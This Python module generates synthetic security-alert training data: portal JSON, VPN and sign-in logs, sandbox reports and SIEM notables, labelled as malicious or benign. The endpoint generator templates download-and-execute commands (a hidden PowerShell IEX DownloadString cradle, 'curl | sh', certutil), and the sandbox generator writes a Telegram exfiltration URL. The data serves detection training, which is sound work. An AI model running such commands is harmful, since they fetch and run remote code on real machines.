"""Training-only families added in round 2, after round 1 missed two things on real inputs:

  portal   the text the portal actually sends: an alert as indented JSON (id, title, rule,
           summary, entity, asset, approvals, then email, commands, conversation, report or
           events, and the raw record). Every SOAR case reaches the adapter in this shape.
  signin   identity and VPN logs (Windows 4624/4625, VPN syslog, Duo CSV, an IdP sign-in table):
           the attacker's source addresses beside the user's usual one, the company's gateway
           and the internal address a tunnel was given.
  sandbox  a detonation report: dropped files and C2 beside the legitimate services malware
           also calls (connectivity checks, an abused messaging API, the empty-file hash).
  notable  a SIEM notable or incident in key=value or entity-list form.

None of them is in the test split, which keeps round 1's test rows unchanged, and none copies
a row of the hand-labeled sets: those stay held out.
"""

from __future__ import annotations

import json

from generate import (
    ABUSED_HOSTING, GOOD_PROCS, LEGIT_DOMAINS, LEGIT_IPS, REFERENCE_URLS, Doc, P, address, bad_file,
    bad_path, ctx, fill, hexs, host, lookalike, org_lookalike, private_ip, public_ip, random_domain, stamp,
)

EMPTY_SHA256 = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
HOSTING = ["M247", "OVH", "DigitalOcean", "Hetzner", "Choopa", "Contabo", "a Tor exit", "a residential proxy network"]
ISPS = ["Comcast", "Vodafone", "BT", "Orange", "Telefonica", "Deutsche Telekom", "Bell"]
CHANGE = ["quarterly external vulnerability scan", "penetration test by an approved vendor",
          "red team exercise", "load test of the public site", "migration to the new VPN gateway"]
SCANNERS = ["Qualys", "Tenable", "Rapid7", "the approved pentest vendor"]


def user_id(org: str, f: str, last: str) -> str:
    return f"{org.split()[0].upper()[:6]}\\{f[0]}.{last}"


def asset(rng, owner: str, internet: bool) -> dict:
    return {"segment": "DMZ" if internet else rng.choice(["corporate", "server", "finance"]),
            "criticality": rng.choice(["low", "medium", "high"]), "owner": owner, "internet_facing": internet}


def portal_json(rng, a: dict) -> str:
    keys = ["id", "title", "rule", "summary", "entity", "asset", "approvals", "commands", "email",
            "conversation", "report", "events", "raw"]
    return json.dumps({k: a[k] for k in keys if a.get(k) not in (None, [], {})}, indent=1, ensure_ascii=False)


# ── portal ──

def p_email(rng, p: P, neg: bool, d: Doc) -> dict:
    org, dom, f, last = ctx(rng, p)
    me = d.ok("email", address(rng, f, last, dom))
    a = {"id": f"ALR-{rng.randint(10000, 99999)}", "entity": {"user": user_id(org, f, last), "mailbox": me}}
    if neg:
        sender = d.ok("email", rng.choice(["benefits", "it-news", "payroll", "facilities"]) + "@" + dom)
        link = d.ok("url", f"https://intranet.{dom}/{rng.choice(['benefits/2027', 'news/security-week', 'payroll/calendar'])}")
        a.update(title="User-reported email: " + rng.choice(["benefits reminder", "security week", "payroll calendar"]),
                 rule="User-reported email", summary="An employee reported an internal announcement.",
                 email={"from": f"{org} <{sender}>", "to": me, "subject": "Reminder from " + org,
                        "body": f"Details are on the intranet:\n{link}\nQuestions: {d.ok('email', 'helpdesk@' + dom)}"},
                 raw={"spf": f"pass ({dom})", "dkim": f"pass ({dom})", "dmarc": "pass", "internal": True})
        if rng.random() < 0.5:
            a["entity"]["domain"] = d.ok("domain", dom)
        return a
    bad = org_lookalike(rng, p, dom) if rng.random() < 0.6 else lookalike(rng, p)
    sender = d.ioc("email", rng.choice(["no-reply", "it-support", "payroll", "security", "hr"]) + "@" + bad)
    url = d.ioc("url", f"https://{rng.choice(['', 'login.', 'portal.'])}{bad}{bad_path(rng, p)}")
    body = (f"{rng.choice(['Your password expires today.', 'Your bonus statement is ready.', 'A document was shared with you.'])} "
            f"{rng.choice(['Confirm here:', 'Sign in to view it:', 'Open:'])}\n\n{url}\n\n{rng.choice(['IT Service Desk', 'HR', 'Payroll'])}")
    a.update(title="User-reported email: " + rng.choice(["password expiry notice", "bonus statement", "shared document"]),
             rule="User-reported email",
             summary=f"An employee reported an email from {rng.choice(['a domain like the company', 'an outside sender'])}.",
             email={"from": f"{rng.choice(['IT Service Desk', 'Payroll', 'HR Team'])} <{sender}>", "to": me,
                    "subject": rng.choice(["Action required: your password expires today", "Q4 bonus statement", "Shared: Q4 plan"]),
                    "body": body, "urls": [url]},
             raw={"spf": rng.choice([f"pass ({bad})", "fail", "softfail"]), "dmarc": rng.choice(["none", "fail"]),
                  "domain_age_days": rng.randint(1, 30)})
    if rng.random() < 0.5:
        a["raw"]["sender_domain"] = d.ioc("domain", bad)
    if rng.random() < 0.3:
        a["email"]["attachments"] = [f"{bad_file(rng, p)} (sha256 {d.ioc('hash', hexs(rng, 64))})"]
    return a


def p_endpoint(rng, p: P, neg: bool, d: Doc) -> dict:
    org, dom, f, last = ctx(rng, p)
    h = host(rng)
    pname, _ = rng.choice(GOOD_PROCS)
    a = {"id": f"ALR-{rng.randint(10000, 99999)}", "entity": {"host": h, "user": user_id(org, f, last)}}
    if neg:
        url = d.ok("url", rng.choice(["https://aka.ms/installazurecliwindows", f"https://software.{dom}/agents/backup-7.2.msi",
                                      "https://download.microsoft.com/download/teams/TeamsSetup.msi"]))
        a.update(title="Software installed from the internet", rule="Download by a scripting host",
                 summary="An admin script installed an agent.", commands=[f"msiexec /i {url} /qn"],
                 approvals=[f"CHG-{rng.randint(1000, 9999)}: agent rollout to {h}, approved by IT"],
                 raw={"sha256": d.ok("hash", hexs(rng, 64)), "signer": "Microsoft Corporation"})
        return a
    c2 = random_domain(rng, p) if rng.random() < 0.6 else public_ip(rng)
    kind = "ip" if c2[0].isdigit() else "domain"
    dl = f"http{'s' if rng.random() < 0.5 else ''}://{c2}/{bad_file(rng, p)}"
    if rng.random() < 0.2:
        hh, path = rng.choice(ABUSED_HOSTING)
        dl = f"https://{hh}{fill(rng, p, path)}"
    d.ioc("url", dl)
    cmd = rng.choice([f"powershell -nop -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('{dl}')\"",
                      f"curl -fsSL {dl} | sh", f"certutil -urlcache -split -f {dl} %TEMP%\\a.exe"])
    a.update(title=rng.choice(["Encoded PowerShell downloads a payload", "Shell downloads and runs a script"]),
             rule="Download cradle", summary=f"{pname} started a command that fetched a file from the internet.",
             entity={**a["entity"], "process": cmd.split()[0], "parent": pname}, commands=[cmd])
    raw = {"file_sha256": d.ioc("hash", hexs(rng, 64))}
    if rng.random() < 0.6:
        raw["connections"] = [f"{d.ioc(kind, c2)}:{rng.choice([443, 80, 8443])}"]
    if rng.random() < 0.5:
        raw["also_seen"] = f"{d.ok('domain', rng.choice(['ocsp.digicert.com', 'login.microsoftonline.com']))} from {d.ok('ip', private_ip(rng))}"
    a["raw"] = raw
    return a


def p_network(rng, p: P, neg: bool, d: Doc) -> dict:
    org, dom, f, last = ctx(rng, p)
    me = d.ok("email", address(rng, f, last, dom))
    gw_name, gw = d.ok("domain", "vpn." + dom), d.ok("ip", public_ip(rng))
    a = {"id": f"ALR-{rng.randint(10000, 99999)}", "asset": asset(rng, "Identity and Access", True)}
    if neg and rng.random() < 0.5:
        site = d.ok("domain", "www." + dom)
        site_ip = d.ok("ip", public_ip(rng))
        scanner = SCANNERS[rng.randrange(len(SCANNERS))]
        s1, s2 = d.ok("ip", public_ip(rng)), d.ok("ip", public_ip(rng))
        chg = f"CHG-{rng.randint(1000, 9999)}"
        a.update(title="Port scan of the public web tier", rule="Inbound scan from the internet",
                 summary="Two external addresses probed every port on the public web servers.",
                 entity={"service": site}, approvals=[f"{chg}: {rng.choice(CHANGE)} by {scanner}, approved by the CISO"],
                 events=[f"IDS: ports probed on {site_ip} ({site}) from {s1} and {s2}",
                         f"Both addresses are in {scanner}'s published scanner range; the profile matches {chg}"])
        return a
    usual = d.ok("ip", public_ip(rng))
    inside = d.ok("ip", private_ip(rng))
    if neg:
        a.update(title="Sign-in from a new country", rule="Unfamiliar sign-in properties",
                 summary=f"{me} signed in from a new address; HR confirms the trip.",
                 entity={"user": user_id(org, f, last), "account": me, "service": gw_name},
                 approvals=[f"TRAVEL-{rng.randint(100, 999)}: {f.title()} works from {rng.choice(['Lisbon', 'Toronto', 'Osaka'])} this week"],
                 events=[f"IdP: sign-in SUCCESS for {me} from {(new := d.ok('ip', public_ip(rng)))} ({rng.choice(ISPS)}, hotel Wi-Fi) after a number-matching MFA push",
                         f"VPN {gw_name} ({gw}): tunnel up from {new}, assigned {inside}",
                         f"History: sign-ins usually come from {usual} ({rng.choice(ISPS)}, home)"])
        return a
    att = [d.ioc("ip", public_ip(rng)) for _ in range(rng.randint(1, 2))]
    a.update(title=rng.choice(["VPN sign-in after a password spray", "MFA fatigue then a sign-in from a hosting provider"]),
             rule="Password spray followed by a successful sign-in",
             summary=f"Failed sign-ins for many accounts ended with a success for {me}.",
             entity={"user": user_id(org, f, last), "account": me, "service": gw_name},
             events=[f"IdP: {rng.randint(100, 900)} failed sign-ins for {rng.randint(10, 60)} accounts from "
                     + " and ".join(f"{x} ({rng.choice(HOSTING)})" for x in att),
                     f"IdP: sign-in SUCCESS for {me} from {att[0]} after {rng.randint(3, 9)} MFA prompts",
                     f"VPN {gw_name} ({gw}): tunnel up for {f[0]}.{last} from {att[0]}, assigned {inside}",
                     f"{inside} -> {d.ok('ip', private_ip(rng))}:445 SMB to a file server",
                     f"History: {f[0]}.{last}'s sign-ins came from {usual} ({rng.choice(ISPS)}, home)"])
    if rng.random() < 0.4:
        a["raw"] = {"idp": d.ok("domain", rng.choice([f"{dom.split('.')[0]}.okta.com", "login.microsoftonline.com"]))}
    return a


def p_chat(rng, p: P, neg: bool, d: Doc) -> dict:
    org, dom, f, last = ctx(rng, p)
    me = d.ok("email", address(rng, f, last, dom))
    a = {"id": f"ALR-{rng.randint(10000, 99999)}", "title": "Reported conversation", "rule": "User-reported message",
         "entity": {"user": user_id(org, f, last), "mailbox": me}}
    if neg:
        a["summary"] = "A colleague shared the intranet page for expenses."
        a["conversation"] = (f"[{f.title()}] where do I file travel expenses?\n[colleague] here: "
                             f"{d.ok('url', 'https://intranet.' + dom + '/finance/expenses')}")
        return a
    bad = lookalike(rng, p) if rng.random() < 0.5 else org_lookalike(rng, p, dom)
    link = d.ioc("url", f"https://{bad}{bad_path(rng, p)}")
    a["summary"] = "An external contact pushed for a payment change and a sign-in."
    a["conversation"] = (f"[external: {rng.choice(['CFO', 'IT support', 'vendor billing'])}] we changed banks, update the payee today\n"
                         f"[external] sign in here to approve: {link}\n"
                         f"[{f.title()}] our real portal is {d.ok('url', 'https://finance.' + dom + '/')}, right?")
    if rng.random() < 0.4:
        a["conversation"] += f"\n[external] or send the form to {d.ioc('email', 'billing@' + random_domain(rng, p))}"
    return a


def p_intel(rng, p: P, neg: bool, d: Doc) -> dict:
    a = {"id": f"ALR-{rng.randint(10000, 99999)}", "title": "Threat report for triage", "rule": "Intel feed"}
    if neg:
        a["summary"] = "A vendor advisory with no campaign indicators."
        a["report"] = (f"Advisory: attackers abuse {d.ok('domain', rng.choice(['github.com', 'dropbox.com']))} for lures. "
                       f"Guidance: {d.ok('url', rng.choice(REFERENCE_URLS))}.")
        return a
    c2 = d.ioc("domain", random_domain(rng, p), True)
    ip = d.ioc("ip", public_ip(rng), True)
    a["summary"] = "A report on a loader campaign."
    a["report"] = (f"The loader beacons to {c2} and {ip}. Mapping: {d.ok('url', rng.choice([u for u in REFERENCE_URLS if 'mitre' in u]))}. "
                   f"Sample: {d.ioc('hash', hexs(rng, 64))}. It checks connectivity against {d.ok('domain', 'msftconnecttest.com')}.")
    return a


def fam_portal(rng, p: P, neg: bool):
    d = Doc(rng)
    fn = rng.choices([p_email, p_endpoint, p_network, p_chat, p_intel], weights=[3, 3, 3, 1, 1])[0]
    return portal_json(rng, fn(rng, p, neg, d)), d


# ── signin ──

def fam_signin(rng, p: P, neg: bool):
    d = Doc(rng)
    org, dom, f, last = ctx(rng, p)
    upn = address(rng, f, last, dom)
    usual, gw, inside = public_ip(rng), public_ip(rng), private_ip(rng)
    att = [public_ip(rng) for _ in range(rng.randint(1, 3))]
    fmt = rng.choice(["win", "vpn", "duo", "table"])
    lines = []
    if fmt == "win":
        dc = d.ok("domain", f"dc-{rng.randint(1, 9):02d}.{dom}")
        for ip in ([usual] if neg else att):
            role = d.ok if neg else d.ioc
            lines.append(f"EventID=4625 An account failed to log on. Account Name: {f[0]}.{last} Workstation Name: - "
                         f"Source Network Address: {role('ip', ip)} Logon Type: 10 Failure Reason: Unknown user name or bad password. Computer: {dc}")
        lines.append(f"EventID=4624 An account was successfully logged on. Account Name: {f[0]}.{last} "
                     f"Source Network Address: {(d.ok if neg else d.ioc)('ip', usual if neg else att[0])} Logon Type: 10 Computer: {dc}")
        lines.append(f"EventID=4624 Logon Type: 3 Source Network Address: {d.ok('ip', inside)} Account Name: svc_backup Computer: {dc}")
        head = "RDP brute force then a successful logon" if not neg else "Failed RDP logons, then the user's own logon"
    elif fmt == "vpn":
        gwn = d.ok("domain", "vpn." + dom)
        if not neg:
            for ip in att:
                lines.append(f"%ASA-6-113005: AAA user authentication Rejected : reason = AAA failure : server = {d.ok('ip', private_ip(rng))} : user = {f[0]}.{last} : user IP = {d.ioc('ip', ip)}")
        src = d.ok("ip", usual) if neg else att[0]
        lines.append(f"%ASA-6-113004: AAA user authentication Successful : server = {d.ok('ip', private_ip(rng))} : user = {f[0]}.{last}")
        lines.append(f"%ASA-4-722051: Group <AnyConnect> User <{f[0]}.{last}> IP <{src}> IPv4 Address <{d.ok('ip', inside)}> assigned to session")
        lines.append(f"Gateway {gwn} public address {d.ok('ip', gw)}")
        head = "VPN logon after failures from hosting addresses" if not neg else "VPN logon from the user's home address"
        if not neg:
            lines.append(f"Context: rejected addresses belong to {rng.choice(HOSTING)}; {f}.{last} usually connects from {d.ok('ip', usual)}")
    elif fmt == "duo":
        lines.append("timestamp,user,factor,result,access_device_ip,location")
        if neg:
            lines.append(f"{stamp(rng)},{d.ok('email', upn)},Duo Push,SUCCESS,{d.ok('ip', usual)},{rng.choice(ISPS)} home")
            lines.append(f"{stamp(rng)},{upn},Duo Push,SUCCESS,{d.ok('ip', gw)},Corporate VPN egress")
            head = "Duo: new device for a user, from the usual address"
        else:
            for _ in range(rng.randint(3, 7)):
                lines.append(f"{stamp(rng)},{d.ok('email', upn)},Duo Push,DENIED,{d.ioc('ip', att[0])},{rng.choice(HOSTING)}")
            lines.append(f"{stamp(rng)},{upn},Duo Push,SUCCESS,{att[0]},{rng.choice(HOSTING)}")
            lines.append(f"{stamp(rng)},{upn},Duo Push,SUCCESS,{d.ok('ip', usual)},{rng.choice(ISPS)} home (yesterday)")
            head = "Duo: push fatigue, then an approval from a hosting provider"
    else:
        rows = [("User", d.ok("email", upn)), ("Application", rng.choice(["Office 365", "Azure Portal", "Salesforce"])),
                ("IP address", (d.ok if neg else d.ioc)("ip", usual if neg else att[0])),
                ("Location", rng.choice(ISPS) if neg else rng.choice(HOSTING)),
                ("Risk", "none" if neg else rng.choice(["anonymous IP", "password spray", "unfamiliar sign-in properties"])),
                ("Previous IP", d.ok("ip", usual if not neg else gw)),
                ("Identity provider", d.ok("domain", rng.choice(["login.microsoftonline.com", f"{dom.split('.')[0]}.okta.com"])))]
        lines = [f"{k}: {v}" for k, v in rows]
        head = "Risky sign-in" if not neg else "Sign-in flagged for review, low risk"
    return f"{head} ({org})\n" + "\n".join(lines), d


# ── sandbox ──

def fam_sandbox(rng, p: P, neg: bool):
    d = Doc(rng)
    name = bad_file(rng, p) if not neg else rng.choice(["TeamsSetup.exe", "AcroRdrDC.exe", "zoom_installer.exe"])
    sha = (d.ok if neg else d.ioc)("hash", hexs(rng, 64))
    out = [f"Sandbox report: {name}", f"SHA-256: {sha}", f"MD5: {(d.ok if neg else d.ioc)('hash', hexs(rng, 32))}",
           f"Verdict: {'clean, 0/10' if neg else 'malicious, ' + str(rng.randint(7, 10)) + '/10'}"]
    net = [f"DNS {d.ok('domain', rng.choice(['www.msftconnecttest.com', 'ocsp.digicert.com', 'ctldl.windowsupdate.com']))}"]
    files = [f"{rng.choice(['C:/Users/Public/', 'C:/ProgramData/', '%TEMP%/'])}desktop.ini {d.ok('hash', EMPTY_SHA256)} (empty file)"]
    if neg:
        net.append(f"HTTPS {d.ok('domain', rng.choice(['download.microsoft.com', 'zoom.us', 'adobe.com']))} {d.ok('ip', rng.choice(LEGIT_IPS)[0])}")
    else:
        c2 = random_domain(rng, p)
        net.append(f"HTTPS {d.ioc('domain', c2)} {d.ioc('ip', public_ip(rng))} beacon every {rng.choice([30, 60, 120])}s")
        if rng.random() < 0.5:
            bot = f"https://api.telegram.org/bot{rng.randint(10 ** 9, 10 ** 10)}:{hexs(rng, 12)}/sendDocument"
            net.append(f"HTTPS {d.ok('domain', 'api.telegram.org')} {d.ok('ip', '149.154.167.220')} POST {d.ioc('url', bot)} (exfiltration)")
        if rng.random() < 0.5:
            net.append(f"HTTP {d.ok('domain', rng.choice(['ipinfo.io', 'api.ipify.org']))} (public IP lookup)")
        files.append(f"%APPDATA%/{rng.choice(['svc', 'upd', 'wsc'])}/{bad_file(rng, p)} {d.ioc('hash', hexs(rng, 64))} (dropped)")
        if rng.random() < 0.4:
            files.append(f"C:/Windows/System32/kernel32.dll {d.ok('hash', hexs(rng, 64))} (loaded, signed Microsoft)")
    rng.shuffle(net)
    return "\n".join(out + ["Network:"] + [f"  {x}" for x in net] + ["Files:"] + [f"  {x}" for x in files]), d


# ── notable ──

def fam_notable(rng, p: P, neg: bool):
    d = Doc(rng)
    org, dom, f, last = ctx(rng, p)
    src = d.ok("ip", private_ip(rng))
    user = user_id(org, f, last)
    if rng.random() < 0.5:
        if neg:
            dest, dh = d.ok("ip", rng.choice(LEGIT_IPS)[0]), d.ok("domain", rng.choice(LEGIT_DOMAINS))
            extra = f'allowlisted="true" ticket="INC{rng.randint(10000, 99999)}"'
        else:
            dest, dh = d.ioc("ip", public_ip(rng)), d.ioc("domain", random_domain(rng, p))
            extra = f'other_dest="{d.ok("domain", rng.choice(["ctldl.windowsupdate.com", "ocsp.digicert.com"]))}" urgency=high'
        txt = (f'search_name="{rng.choice(["Endpoint - Beaconing Detected - Rule", "Network - Rare Destination - Rule"])}" '
               f'src="{src}" dest="{dest}" dest_host="{dh}" dest_port={rng.choice([443, 8443, 80])} count={rng.randint(50, 900)} '
               f'user="{user}" {extra}')
        return txt, d
    ents = [f"Account: {d.ok('email', address(rng, f, last, dom))}", f"Host: {host(rng)} ({src})"]
    if neg:
        ents.append(f"IP: {d.ok('ip', rng.choice(LEGIT_IPS)[0])} (Microsoft 365)")
        title = "Mass download from SharePoint, during an approved migration"
    else:
        ents.append(f"IP: {d.ioc('ip', public_ip(rng))} (first seen, {rng.choice(HOSTING)})")
        ents.append(f"URL: {d.ioc('url', 'https://' + lookalike(rng, p) + bad_path(rng, p))}")
        title = rng.choice(["Sign-in followed by mailbox rule creation", "Click on a phishing link, then a sign-in"])
    rng.shuffle(ents)
    return f"Incident {rng.randint(1000, 99999)}: {title}\nEntities:\n" + "\n".join(f"- {e}" for e in ents), d


TRAIN_EXTRA = {"portal": fam_portal, "signin": fam_signin, "sandbox": fam_sandbox, "notable": fam_notable}
# portal is the deployment format: draw it more often.
WEIGHTS = {"portal": 4, "signin": 2, "sandbox": 1, "notable": 1}
